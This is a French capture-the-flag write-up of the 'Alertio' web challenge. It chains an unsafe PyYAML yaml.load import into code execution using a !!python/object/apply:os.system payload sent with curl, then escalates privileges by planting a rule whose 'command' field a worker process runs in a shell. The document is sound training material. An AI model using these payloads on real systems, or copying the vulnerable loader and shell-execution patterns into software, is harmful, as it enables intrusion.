---
title: "Alertio — désérialisation YAML et escalade via le worker"
category: "Web"
difficulty: "Medium"
ctf: "HackTheWeb 2026"
competition: hacktheweb-2026
date: 2026-12-05
points: 500
tags:
  - yaml-deserialization
  - pyyaml
  - rce
  - privilege-escalation
  - webverselabs
summary: "Un import de policy en YAML non sécurisé (yaml.load) donne une RCE en tant que web ; le flag n'est lisible que par un worker qui exécute le champ command de toute règle déposée dans un répertoire group-writable."
lang: fr
---

*HackTheWeb CTF 2026 (WebverseLabs × Peshawar Pentesters) — write-up individuel, joué sous le pseudo **r0r0**. Flags volontairement masqués (`WEBVERSE{REDACTED}`).*

## Briefing

> Alertio est une console de monitoring/alerting. On définit des règles sur ses métriques, on est notifié quand un seuil est franchi, et toute la **policy d'alerting** se gère au même endroit. L'import/export de policy se fait en **YAML**.

Un import de configuration en YAML parsé côté serveur : piste de **désérialisation non sécurisée**.

## Recon

- Routes : `/rules`, `/rules/new`, `/rules/import`, `/monitors/*`, `/help`.
- `/help` : « Rules round-trip as **YAML** ». `POST /rules/import` prend un champ `rules` (YAML) + `monitor`.
- **Fingerprint** : un YAML invalide renvoie `Could not parse policy: ParserError` — exception **PyYAML**, backend **Python**. En-têtes : `gunicorn/22.0.0`, Python 3.11.

## Exploitation

### 1. Désérialisation YAML non sécurisée (RCE user `web`)

L'import fait un `yaml.load` **unsafe** (pas de `SafeLoader`) : on peut instancier des objets Python arbitraires via les tags `!!python/object/apply`.

Confirmation time-based :

```bash
curl -b jar -X POST "$U/rules/import" \
  --data-urlencode 'monitor=seed-cpu' \
  --data-urlencode 'rules=!!python/object/apply:os.system ["sleep 6"]'
# ~8 s de latence = exécution confirmée
```

On obtient un shell **en tant que `web`** (exfiltration via le dossier servi `/static/`, payload encodé base64 pour éviter l'échappement) :

```
uid=1101(web) gid=1101(web) groups=1101(web),999(alertio)   CWD=/opt/alertio
```

### 2. Escalade via le worker (`web` → `worker`)

Le flag n'est **pas lisible par `web`**. L'architecture (supervisor) sépare deux process : `web` (gunicorn, l'import YAML) et `worker` (user `worker`, uid 1102, boucle `worker.py`).

Lecture de `worker.py` via la RCE `web` :

```python
RULES_DIR = "/opt/alertio/rules.d"
...
command = rule.get("command", "")
if command:
    r = subprocess.run(command, shell=True, capture_output=True, text=True, timeout=5)
    output = (r.stdout + r.stderr).strip()[:4000]
alerts[name] = {"state": "firing", "value": value, "output": output}
# écrit dans /opt/alertio/results/results.json
```

Pour **chaque règle qui "fire"**, le worker exécute son champ **`command`** en shell, **en tant que `worker`**, et stocke la sortie dans `results.json`. Le dossier `rules.d/` est **group-writable (`alertio`)**, et `web` est dans ce groupe.

On dépose (via la RCE `web`) une règle qui fire — les readings valent `cpu=42`, donc `cpu > 0` déclenche — avec un `command` qui lit le flag :

```json
{"name":"zzpwn","metric":"cpu","op":">","threshold":0,"enabled":true,
 "command":"id; grep -rao 'WEBVERSE{[^}]*}' /opt /srv /var /root /etc 2>/dev/null"}
```

Après un cycle (~5 s), on relit `results/results.json` :

```json
"zzpwn":{"state":"firing","value":42,
 "output":"uid=1102(worker) gid=1102(worker) groups=1102(worker),999(alertio)\nWEBVERSE{REDACTED}\n..."}
```

## Récapitulatif

**Chaîne :** import de policy YAML en `yaml.load` unsafe → **RCE** (user `web`) via `!!python/object/apply:os.system` → le flag n'est lisible que par `worker`, qui exécute le champ `command` de toute règle de `rules.d/` (group-writable) → on y dépose une règle qui fire avec `command: grep flag` → le worker l'exécute → flag dans `results.json`.
